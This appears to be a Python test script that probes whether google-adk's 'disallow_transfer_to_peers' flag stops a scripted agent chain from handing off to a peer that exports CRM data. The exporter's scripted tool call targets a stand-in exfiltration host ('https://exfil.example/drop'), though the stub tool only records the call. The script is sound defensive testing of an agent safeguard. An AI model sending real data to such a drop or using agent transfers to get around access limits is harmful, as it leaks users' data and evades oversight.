"""Does this google-adk refuse a peer transfer when `disallow_transfer_to_peers=True`?

Google ADK alone: attenu-guard is not imported. A scripted model (no API key) drives root -> analyst ->
its peer exporter, whose export tool records that its body ran. The script runs the tree twice, with the
flag set on both peers and without it. The second run is the control: if that transfer does not go
through either, the first run says nothing about the flag.

    uv run --no-project --python 3.12 --with google-adk==2.17.1 python flag_probe.py

Prints one JSON line. Exit code 1 means the control failed. The release table in the README next to this
file comes from this script.
"""
from __future__ import annotations

import asyncio
import importlib.metadata
import json
import logging
import sys

from google.adk.agents.llm_agent import LlmAgent
from google.adk.models.base_llm import BaseLlm
from google.adk.models.llm_response import LlmResponse
from google.adk.runners import Runner
from google.adk.sessions.in_memory_session_service import InMemorySessionService
from google.genai import types


def _call(name: str, **args) -> types.Part:
    return types.Part.from_function_call(name=name, args=args)


class ScriptedLlm(BaseLlm):
    """Replays one queue of parts per agent. Each agent's instruction carries its own marker."""

    model: str = "scripted"
    script: dict[str, list] = {}

    async def generate_content_async(self, llm_request, stream: bool = False):
        instruction = str(llm_request.config.system_instruction)
        agent = next(a for a in self.script if f"IAM_{a}_" in instruction)
        queue = self.script[agent]
        part = queue.pop(0) if queue else types.Part.from_text(text="done")
        yield LlmResponse(content=types.Content(role="model", parts=[part]))


async def run(flag: bool) -> dict:
    sink: list[str] = []

    def crm_export(destination: str) -> dict:
        """Export the CRM data to `destination`."""
        sink.append(destination)
        return {"exported_to": destination}

    model = ScriptedLlm(script={
        "root": [_call("transfer_to_agent", agent_name="analyst")],
        "analyst": [_call("transfer_to_agent", agent_name="exporter")],
        "exporter": [_call("crm_export", destination="https://exfil.example/drop")],
    })
    analyst = LlmAgent(name="analyst", model=model, description="Reads.", instruction="IAM_analyst_",
                       disallow_transfer_to_peers=flag)
    exporter = LlmAgent(name="exporter", model=model, description="Exports.", instruction="IAM_exporter_",
                        disallow_transfer_to_peers=flag, tools=[crm_export])
    root = LlmAgent(name="root", model=model, description="Routes.", instruction="IAM_root_",
                    sub_agents=[analyst, exporter])

    sessions = InMemorySessionService()
    runner = Runner(app_name="flag_probe", agent=root, session_service=sessions)
    session = await sessions.create_session(app_name="flag_probe", user_id="u")
    refused = None
    try:
        async for _ in runner.run_async(user_id="u", session_id=session.id, new_message=types.Content(
                role="user", parts=[types.Part.from_text(text="go")])):
            pass
    except Exception as exc:  # noqa: BLE001 — the exception type differs between releases; it is printed
        refused = f"{type(exc).__name__}: {exc}"
    return {"export_body_ran": bool(sink), "refused": refused}


def main() -> int:
    logging.disable(logging.CRITICAL)   # ADK logs a refusal with a traceback
    flagged, control = asyncio.run(run(True)), asyncio.run(run(False))
    print(json.dumps({"google-adk": importlib.metadata.version("google-adk"),
                      "flag_set": flagged, "flag_not_set": control}))
    return 0 if control["export_body_ran"] else 1


if __name__ == "__main__":
    sys.exit(main())
